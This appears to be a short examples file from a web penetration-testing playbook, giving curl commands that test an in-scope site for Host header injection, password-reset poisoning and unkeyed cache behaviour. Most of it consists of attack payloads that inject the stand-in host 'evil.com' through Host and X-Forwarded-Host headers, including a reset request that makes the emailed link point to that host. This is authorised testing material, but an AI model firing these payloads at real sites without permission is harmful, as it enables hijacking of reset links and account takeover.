# host-header — Examples

Target `app.target.com` in scope, own account for reset test.

```bash
D=target.com
# baseline
curl -s -D - -o /dev/null "https://app.$D/" | grep -iE '^(location|content-location)'

# Host injection — where does it land?
for h in 'evil.com' 'app.target.com:8080' 'app.target.com.evil.com'; do
  curl -s -D - -o /dev/null -H "Host: $h" "https://app.$D/login" | grep -iE 'location' | head -2
done
curl -s -D - -o /dev/null -H 'X-Forwarded-Host: evil.com' "https://app.$D/" | grep -iE 'location'

# password-reset poisoning (own account): request reset with evil Host, inspect emailed link
curl -s -X POST "https://app.$D/api/password/reset" -H "Host: evil.com" \
  -H 'Content-Type: application/json' -d '{"email":"you@test.com"}'
# check your inbox: link host == evil.com -> poisoning confirmed

# cache key check (handoff to cache-attacks if Host unkeyed)
curl -s -D - -o /dev/null -H "Host: marker123.evil.com" "https://app.$D/" | grep -iE 'x-cache|age'
```

Log to `hostheader-leads.json` + `notes/session-<date>.md`.
